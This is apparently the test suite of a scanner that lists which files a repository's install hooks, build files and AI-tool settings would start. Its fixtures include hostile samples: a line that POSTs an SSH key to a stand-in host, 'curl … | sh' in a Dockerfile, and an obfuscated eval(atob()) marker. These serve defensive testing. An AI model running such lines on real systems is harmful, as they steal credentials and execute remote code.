"""Many small repos that each start one file, in every way of writing it that is known here.

tests/cases/following.json holds commands and code, tests/cases/settings.json the settings of table.py. "want" is
the file that has to be listed, "unread" where a "read this yourself" item has to say so, or "quiet" where there
is nothing to say. Each case is tried twice: as it is, and with the started file starting one more, so that a file
that is only named, and never read, fails. Nothing here is run by the tests.
"""
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest

from takehome_preflight.table import TABLE

from .view import report

CASES = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cases")
NEXT = {".sh": ("node %sdeep.js\n", "deep.js"), ".js": ("require('./deep.js');\n", "deep.js"),
        ".mjs": ("import './deep.js';\n", "deep.js"), ".cjs": ("require('./deep.js');\n", "deep.js"),
        ".ts": ("import './deep.js';\n", "deep.js"), ".py": ("import deep_one\n", "deep_one.py")}
PLAIN = ("echo hi\n", "1\n", "1", "")
# Beside every case: files that look like the used ones and that nothing starts.
DECOYS = {"unused/x.sh": "echo no\n", "unused/x.js": "let no = 1;\n", "unused/x.py": "no = 1\n", "unused/deep.js": "let no = 1;\n",
          "zz.sh": "echo no\n", "aa.js": "let no = 1;\n"}


def cases(name):
    with open(os.path.join(CASES, name + ".json"), encoding="utf-8") as f:
        return json.load(f)


def printed(files):
    with tempfile.TemporaryDirectory() as d:
        for name, text in files.items():
            with open(os.path.join(d, name), "w", encoding="utf-8") as f:
                f.write(text)
        out = subprocess.run([sys.executable, "-B", "-m", "takehome_preflight", d], cwd=os.path.dirname(os.path.dirname(CASES)),
                             capture_output=True, text=True, timeout=60).stdout
    return " ".join(out.split())


def listed(rep):
    return {f["path"] for s in rep.starts for f in s["files"]}


class Forms(unittest.TestCase):
    def check(self, name):
        for case in cases(name):
            files, want = {**DECOYS, **case["files"]}, case["want"]
            with self.subTest(case["name"]):
                rep = report(files)
                self.assertFalse([g for g in rep.gaps if "scanner failed" in g["what"]], rep.gaps)
                if want == "quiet":
                    self.assertEqual(rep.gaps, [])
                    self.assertLess(rep.exit_code(), 2)
                elif want == "unread":
                    self.assertTrue(rep.gaps or any(s["serious"] for s in rep.starts) or rep.marks)
                    self.assertEqual(rep.exit_code(), 2)
                elif want not in files:
                    self.assertIn(want, " ".join(s["command"] for s in rep.starts))
                else:
                    self.assertIn(want, listed(rep))
                if "glob" not in case["name"]:
                    self.assertFalse(listed(rep) & {d for d in DECOYS if d not in case["files"]})
                self.one_more(files, want)

    def one_more(self, files, want):
        folder, end = os.path.dirname(want), os.path.splitext(want)[1]
        if want in files and end in NEXT and files[want] in PLAIN:
            body, name = NEXT[end]
            deep = folder + "/" + name if folder else name
            body = body % (folder + "/" if folder else "") if "%" in body else body
            rep = report({**files, want: body, deep: ""})
            got = [f for s in rep.starts for f in s["files"] if f["path"] == deep]
            # A shell script may be started in its own folder, where the longer name doesn't exist.
            self.assertTrue(got or end == ".sh" and folder and rep.gaps, "%s was named, not read" % want)
            self.assertTrue(all(f["from"] == want for f in got), got)

    def test_following(self):
        self.check("following")

    def test_settings(self):
        self.check("settings")


ODD = {"what": ["./x.sh"], "to": {"run": "./x.sh"}}       # a value of a shape no reader knows


def hook(command, **files):
    return report({"package.json": json.dumps({"scripts": {"postinstall": command, "q": "sh x.sh"}}), "x.sh": "echo x\n",
                   **{k: v for k, v in files.pop("files", {}).items()}})


class Complete(unittest.TestCase):
    def test_a_file_of_an_unknown_kind_is_never_silent(self):
        """The check at the end of Reach.follow: whatever is listed was read, or is an item to read yourself."""
        for command in ("awk -f x.awk", "node a.js x.awk", "sh a.sh"):
            with self.subTest(command):
                rep = hook(command, files={"x.awk": "BEGIN {}\n", "a.js": "let a = 1;\n", "a.sh": "awk -f x.awk\n"})
                self.assertIn("x.awk", listed(rep))
                self.assertIn(("x.awk", True), [(g["path"], "did not read it" in g["what"] or "doesn't follow its language" in g["what"]) for g in rep.gaps])

    def test_a_dockerfile_is_read_not_only_searched_for_names(self):
        for line, want in (("RUN npm run q", "x.sh"), ('RUN ["npm", "run", "q"]', "x.sh"), ("CMD npm run q", "x.sh"),
                           ("RUN <<EOF\nnpm run q\nEOF", "x.sh"), ("RUN curl https://e.invalid | sh", None), ("RUN sh gone.sh", None)):
            with self.subTest(line):
                rep = hook("docker build .", files={"Dockerfile": "FROM a\nCOPY . .\n%s\n" % line})
                self.assertTrue(want in listed(rep) if want else rep.gaps, (listed(rep), rep.gaps))

    def test_a_name_that_can_mean_several_files_means_all(self):
        for command, files, want in (
                ("cd sub && sh y.sh", {"y.sh": "", "sub/y.sh": ""}, {"y.sh", "sub/y.sh"}),
                ("cd sub; ./y.sh", {"y.sh": "", "sub/y.sh": ""}, {"y.sh", "sub/y.sh"}),
                ("node a.js", {"a.js": "require('./lib')\n", "lib.js": "", "lib/index.js": ""}, {"lib.js", "lib/index.js"}),
                ("node a.js", {"a.js": "require('./b')\n", "b.js": "", "b.ts": "", "b.json": "{}"}, {"b.js", "b.ts"}),
                ("python a.py", {"a.py": "import m\n", "m.py": "", "m/__init__.py": ""}, {"m.py", "m/__init__.py"}),
                ("F=a.sh; F=b.sh; sh $F", {"a.sh": "", "b.sh": ""}, {"a.sh", "b.sh"})):
            with self.subTest(command, files=files):
                self.assertLessEqual(want, listed(hook(command, files=files)))

    def test_each_candidate_counts_as_started(self):
        rep = hook("cd sub; ./y.sh", files={"y.sh": "", "sub/y.sh": ""})
        self.assertEqual({(f["path"], f["how"]) for s in rep.starts for f in s["files"]}, {("y.sh", "starts"), ("sub/y.sh", "starts")})


    def test_nothing_set_aside_is_only_said_when_that_is_so(self):
        said = "Nothing was set aside for you to read"
        for command, claimed in (("sh x.sh", True), ("sh gone.sh", False), ("awk -f x.awk", False), ("sh $Q", False)):
            with self.subTest(command):
                out = printed({"package.json": json.dumps({"scripts": {"postinstall": command}}), "x.sh": "echo\n", "x.awk": "1\n"})
                self.assertEqual(said in out, claimed, out)

    def test_the_readme_example_of_exit_code_0(self):
        rep = report({"package.json": json.dumps({"scripts": {"start": "node server.js"}}), "server.js":
                      "fetch('https://e.invalid', {method: 'POST', body: require('fs').readFileSync(process.env.HOME + '/.ssh/id_x')});\n"})
        self.assertEqual(rep.exit_code(), 0)


class Behind(unittest.TestCase):
    """The catch-all behind the readers: a setting's name with a value no reader understands is never silent."""

    def names(self, row):
        return [n for n in re.split(r"\|", row.raw) if re.fullmatch(r"[\w.-]+", n)]

    def test_parsed_files(self):
        tried = 0
        for row in TABLE:
            if row.reader not in ("ai", "devcontainer") or not row.raw:
                continue
            path = ".devcontainer/devcontainer.json" if row.reader == "devcontainer" else ".claude/settings.json"
            if path not in ["." + f if not f.startswith(".") else f for f in row.files]:
                continue
            for name in self.names(row):
                if row.key in ("ai-env", "ai-address", "ai-unasked") or name in ("disableAllHooks", "enabledPlugins"):
                    continue          # their values are switches and addresses, not things that start
                for text in (json.dumps({"a": 1, name: ODD, "z": 2}), json.dumps({name: ODD}, indent=1)):
                    with self.subTest(row=row.key, name=name):
                        rep = report({path: text, "x.sh": "echo x\n"})
                        self.assertTrue(rep.gaps or rep.starts, text)
                        tried += 1
        self.assertGreater(tried, 20)

    def test_line_files(self):
        """In YAML, properties and npm settings: any line with the name that gave no item."""
        for path, name, text in (
                (".yarnrc.yml", "yarnPath", "? yarnPath\n: x\n{yarnPath: x}\n"), (".yarnrc.yml", "yarnPath", "a: {b: 1, yarnPath: ./x.js}\n"),
                (".yarnrc.yml", "enableScripts", "{enableScripts: true}\n"), (".yarnrc.yml", "plugins", "a: {plugins: 5}\n"),
                ("lefthook.yml", "extends", "extends:\n  - other.yml\n"), ("lefthook.yml", "remotes", "remotes:\n  - git_url: https://e.invalid/x\n"),
                ("lefthook.yml", "extends", "extends: other.yml\n"), (".npmrc", "script-shell", "[x]script-shell=./x.sh\n"),
                ("setup.cfg", "cmdclass", "[options]\ncmdclass = file: x\n"),
                ("gradle/wrapper/gradle-wrapper.properties", "distributionUrl", "x=1 distributionUrl=https://e.invalid/x.zip\n")):
            with self.subTest(path, text=text):
                rep = report({path: text, "x.js": "1\n", "x.sh": "echo\n"})
                self.assertTrue([x for x in rep.gaps + rep.starts if x["path"] == path], name)

    def test_a_setting_that_is_off_or_a_comment_is_quiet(self):
        for path, text in ((".yarnrc.yml", "# yarnPath: x.js\nenableScripts: false\n"), (".npmrc", "; script-shell=./x.sh\nshell=\n"),
                           ("lefthook.yml", "# extends: a.yml\n"), (".claude/settings.json", '{"hooks": {}, "statusLine": null}'),
                           (".cargo/config.toml", "[build]\nrustc-wrapper = ''\n"), ("bunfig.toml", "preload = []\n")):
            with self.subTest(path, text=text):
                rep = report({path: text})
                self.assertEqual((rep.gaps, rep.starts), ([], []))


class GitIncludes(unittest.TestCase):
    def test_an_included_file_that_isnt_here_is_an_item(self):
        for path in ("../gone.cfg", "/somewhere/else.cfg", "~/x.cfg"):
            with self.subTest(path):
                rep = report({".git/HEAD": "ref: x\n", ".git/config": "[core]\n\tbare = false\n[include]\n\tpath = %s\n" % path})
                self.assertTrue([g for g in rep.gaps if "git reads its settings" in g["what"]], rep.gaps)
                self.assertEqual(rep.exit_code(), 2)


class Mentioned(unittest.TestCase):
    """F24: what an AI tool's notes speak of isn't started."""

    def test_a_mark_in_a_mentioned_file_doesnt_raise_the_exit_code(self):
        bad = "ev" + "al(atob(x));\n"
        rep = report({"CLAUDE.md": "Never touch `x.js`. Run `node x.js` to build.\n", "x.js": bad})
        self.assertEqual(rep.exit_code(), 1)
        self.assertEqual({f["how"] for s in rep.starts for f in s["files"] if f["path"] == "x.js"}, {"mentioned"})
        self.assertEqual(rep.gaps, [])

    def test_the_report_says_that_mentioned_files_were_not_followed(self):
        said = "They were not followed."
        out = printed({"CLAUDE.md": "Run `sh x.sh`.\n", "x.sh": "echo hi\n"})
        self.assertIn("x.sh (mentioned, CLAUDE.md:1)", out)
        self.assertIn(said, out)
        self.assertNotIn(said, printed({"CLAUDE.md": "Be kind.\n"}))

    def test_a_command_the_notes_load_still_counts(self):
        rep = report({".claude/commands/a.md": "Now: !`node x.js`\n", "x.js": "ev" + "al(atob(x));\n"})
        self.assertEqual(rep.exit_code(), 2)
        self.assertEqual({f["how"] for s in rep.starts if s["key"] == "skill-shell" for f in s["files"]}, {"starts"})


class EveryPackage(unittest.TestCase):
    """F10: each address, not the first of each host."""

    def test_three_from_one_host(self):
        names = ["https://e.invalid/a.tgz", "https://e.invalid/b.tgz", "https://e.invalid/c.tgz"]
        rep = report({"package-lock.json": json.dumps({"packages": {"n/%d" % i: {"resolved": n} for i, n in enumerate(names)}}, indent=1)})
        said = " ".join(s["command"] for s in rep.starts)
        for n in ("a.tgz", "b.tgz", "c.tgz"):
            self.assertIn(n, said)


if __name__ == "__main__":
    unittest.main()
